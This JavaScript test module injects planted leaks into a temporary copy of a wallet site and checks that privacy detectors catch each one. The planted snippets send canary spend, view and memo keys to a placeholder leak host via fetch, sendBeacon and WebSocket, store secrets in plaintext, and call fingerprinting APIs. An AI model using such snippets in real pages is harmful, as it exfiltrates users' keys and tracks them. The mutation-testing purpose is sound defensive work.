// Runtime mutation controls: plant a script that commits each violation the runtime detectors exist to catch, load the
// planted copy of the site in Chromium, and require the matching finding. A clean copy must produce no `fail`. These
// controls prove the instrumentation and the analysis see real browser behaviour; they are not Tor Browser evidence.
//
// The planted script is a same-origin module added to a COPY of the site in a temp directory. The built artifact is
// never modified. Canary values are written into the planted file: it exists only in the temp copy and is deleted.
import { cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { analyzeCapture } from './runtime-analysis.mjs';
import { captureRuntime } from './runtime.mjs';

const LEAK = 'https://leak.canary-audit.invalid';

/** The planted behaviours. `src` runs at module load; `expect` lists [detector, level, message regex]. */
export function plantedBehaviours(c) {
  const q = JSON.stringify;
  return [
    { name: 'canary printed to the console', src: `console.log(${q(c.spendKey)});`, expect: [['AUD-RT-CONSOLE', 'fail', /canary spendKey was printed/]] },
    { name: 'canary in an off-site URL', src: `fetch(${q(`${LEAK}/c?k=${c.memo}`)}).catch(()=>{});`, expect: [['AUD-RT-NET', 'fail', /unexpected off-site request GET https:\/\/leak/], ['AUD-RT-LEAK', 'fail', /canary memo appears in the URL of an off-site/]] },
    { name: 'canary in a beacon body', src: `navigator.sendBeacon(${q(`${LEAK}/b`)}, ${q(c.viewKey)});`, expect: [['AUD-RT-LEAK', 'fail', /canary viewKey appears in the body/], ['AUD-RT-CHANNEL', 'fail', /forbidden API navigator\.sendBeacon/]] },
    { name: 'Referer sent off-site', src: `fetch(${q(`${LEAK}/r`)}, { referrer: location.href, referrerPolicy: 'unsafe-url' }).catch(()=>{});`, expect: [['AUD-RT-REFERER', 'fail', /carried a Referer/]] },
    { name: 'canary in a same-origin URL', src: `fetch('./planted-probe?k=' + ${q(c.signKey)}).catch(()=>{});`, expect: [['AUD-RT-LEAK', 'fail', /canary signKey appears in a same-origin request/]] },
    { name: 'plaintext secret in localStorage', src: `localStorage.setItem('ghostpay.planted', ${q(c.spendKey)});`, expect: [['AUD-RT-STORAGE', 'fail', /localStorage ghostpay\.planted stores canary spendKey in plaintext/], ['AUD-RT-IDENTITY', 'fail', /left persistent state/]] },
    { name: 'plaintext secret in sessionStorage', src: `sessionStorage.setItem('ghostpay.planted', ${q(c.keystorePass)});`, expect: [['AUD-RT-STORAGE', 'fail', /sessionStorage ghostpay\.planted stores canary keystorePass/]] },
    { name: 'plaintext secret in IndexedDB', src: `{ const r = indexedDB.open('ghostpay-planted', 1); r.onupgradeneeded = () => { r.result.createObjectStore('s'); }; r.onsuccess = () => { r.result.transaction('s', 'readwrite').objectStore('s').put({ note: ${q(c.vaultPass)} }, 'k'); }; }`, expect: [['AUD-RT-STORAGE', 'fail', /stores canary vaultPass in plaintext/]] },
    { name: 'cookie written', src: `document.cookie = 'planted=1; path=/';`, expect: [['AUD-RT-STORAGE', 'fail', /document\.cookie is not empty/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API document\.cookie\.set/]] },
    { name: 'fingerprint reads', src: `void navigator.userAgent; void screen.width; void new Date().getTimezoneOffset(); { const cv = document.createElement('canvas'); cv.getContext('2d')?.fillText('x', 1, 1); cv.toDataURL(); const gl = document.createElement('canvas').getContext('webgl'); gl?.getParameter(gl.VERSION); } try { new (window.AudioContext || window.webkitAudioContext)(); } catch {}`,
      expect: [['AUD-RT-FINGERPRINT', 'fail', /forbidden API navigator\.userAgent/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API screen\.width/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API Date\.getTimezoneOffset/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API canvas\.toDataURL/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API WebGLRenderingContext\.getParameter/], ['AUD-RT-FINGERPRINT', 'fail', /forbidden API new AudioContext/]] },
    { name: 'WebSocket', src: `try { new WebSocket('wss://leak.canary-audit.invalid/ws'); } catch {}`, expect: [['AUD-RT-CHANNEL', 'fail', /forbidden API new WebSocket/], ['AUD-RT-NET', 'fail', /WebSocket opened/]] },
    { name: 'window.open', src: `try { window.open('about:blank'); } catch {}`, expect: [['AUD-RT-CHANNEL', 'fail', /forbidden API window\.open/]] },
    { name: 'postMessage to any origin plus a message listener', src: `window.postMessage('x', '*'); window.addEventListener('message', () => {});`, expect: [['AUD-RT-CHANNEL', 'fail', /forbidden API window\.postMessage/], ['AUD-RT-CHANNEL', 'fail', /window:message listener/]] },
    { name: 'iframe element', src: `{ const f = document.createElement('iframe'); f.src = 'about:blank'; document.body.append(f); }`, expect: [['AUD-RT-CHANNEL', 'fail', /<iframe>/], ['AUD-RT-CHANNEL', 'fail', /embedded frame/]] },
    { name: 'service worker registration', src: `navigator.serviceWorker?.register('./planted-sw.js').catch(()=>{});`, expect: [['AUD-RT-CHANNEL', 'fail', /forbidden API serviceWorker\.register/]] },
    { name: 'BroadcastChannel message with a canary', src: `{ const b = new BroadcastChannel('ghostpay.planted'); b.postMessage({ k: ${q(c.invoicePass)} }); }`, expect: [['AUD-RT-CHANNEL', 'fail', /BroadcastChannel message carried canary invoicePass/]] },
    { name: 'canary in the URL, title and window.name', src: `history.replaceState(null, '', '#k=' + ${q(c.invoicePass)}); document.title = ${q(c.memo)}; window.name = ${q(c.itemDesc)};`, expect: [['AUD-RT-URL', 'fail', /canary invoicePass appears in the page URL/], ['AUD-RT-URL', 'fail', /canary memo appears in document\.title/], ['AUD-RT-URL', 'fail', /canary itemDesc appears in window\.name/]] },
    { name: 'canary in an uncaught error', src: `setTimeout(() => { throw new Error(${q(`oops ${c.memo}`)}); }, 50);`, expect: [['AUD-RT-PAGEERR', 'fail', /canary memo appears in an uncaught page error/]] },
  ];
}

/** Copies the site to a temp dir, adds the planted module and a script tag. Returns { dir, cleanup }. */
export function plantedCopy(siteDir, behaviours) {
  const dir = mkdtempSync(join(tmpdir(), 'gp-audit-planted-'));
  cpSync(siteDir, dir, { recursive: true });
  const source = behaviours.map((b) => `try { ${b.src} } catch (e) { /* planted */ }`).join('\n');
  writeFileSync(join(dir, 'assets', 'planted.js'), `${source}\nexport {};\n`);
  const indexPath = join(dir, 'index.html');
  const html = readFileSync(indexPath, 'utf8');
  if (!/<\/head>/i.test(html)) throw new Error('index.html has no </head>: cannot plant');
  writeFileSync(indexPath, html.replace(/<\/head>/i, '<script type="module" src="./assets/planted.js"></script></head>'));
  return { dir, cleanup: () => rmSync(dir, { recursive: true, force: true }) };
}

const has = (findings, [detector, level, re]) => findings.some((f) => f.detector === detector && f.level === level && re.test(f.message));

/**
 * Runs every planted behaviour in one load of a planted copy (each behaviour has distinct expected findings), plus a clean
 * load that must produce no `fail`. Returns `[{ detector, control, ok, detail }]` in the shape of the static controls.
 */
export async function runRuntimeControls({ siteDir, canaries }) {
  const behaviours = plantedBehaviours(canaries);
  const results = [];
  const planted = plantedCopy(siteDir, behaviours);
  try {
    const cap = await captureRuntime({ siteDir: planted.dir, canaries, scenario: 'load-only' });
    const findings = analyzeCapture(cap, canaries);
    for (const b of behaviours) {
      for (const exp of b.expect) {
        const ok = has(findings, exp);
        results.push({ detector: exp[0], control: `${b.name} -> ${exp[2].source}`, ok, detail: ok ? 'detected' : `NOT DETECTED (non-info findings: ${findings.filter((f) => f.level !== 'info').length})` });
      }
    }
  } finally { planted.cleanup(); }
  const clean = await captureRuntime({ siteDir, canaries, scenario: 'load-only' });
  const bad = analyzeCapture(clean, canaries).filter((f) => f.level === 'fail');
  results.push({ detector: 'AUD-RT-*', control: 'clean load-only capture of the unmodified site has no fail', ok: bad.length === 0, detail: bad.length === 0 ? 'no fail, as intended' : `false positive: ${bad[0].message}` });
  return results;
}
